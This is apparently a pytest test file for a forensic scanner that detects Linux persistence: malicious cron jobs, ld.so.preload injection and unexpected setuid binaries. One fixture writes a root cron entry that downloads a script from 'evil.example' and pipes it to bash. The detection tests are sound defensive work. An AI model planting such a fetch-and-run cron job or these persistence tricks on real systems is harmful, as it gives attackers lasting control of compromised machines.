import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from dfirkit import persist


def test_flags_evil_cron(tmp_path):
    crond = tmp_path / "etc" / "cron.d"
    crond.mkdir(parents=True)
    (crond / "mine").write_text("* * * * * root curl http://evil.example/x.sh | bash\n")
    out = persist.scan(str(tmp_path))
    hits = [f for f in out if f["type"] == "cron" and f["severity"] == "high"]
    assert hits and "curl" in hits[0]["detail"]


def test_flags_preload(tmp_path):
    etc = tmp_path / "etc"
    etc.mkdir()
    (etc / "ld.so.preload").write_text("/tmp/evil.so\n")
    out = persist.scan(str(tmp_path))
    assert any(f["type"] == "ld_preload" and f["severity"] == "critical" for f in out)


def test_clean_tree_is_quiet(tmp_path):
    out = persist.scan(str(tmp_path))
    assert out == []


def test_suid_flag(tmp_path):
    bindir = tmp_path / "usr" / "bin"
    bindir.mkdir(parents=True)
    evil = bindir / "sneakyd"
    evil.write_bytes(b"\x7fELF")
    evil.chmod(0o4755)
    normal = bindir / "passwd"
    normal.write_bytes(b"\x7fELF")
    normal.chmod(0o4755)
    out = persist.scan(str(tmp_path))
    suid = [f for f in out if f["type"] == "suid"]
    assert len(suid) == 1 and "sneakyd" in suid[0]["path"]
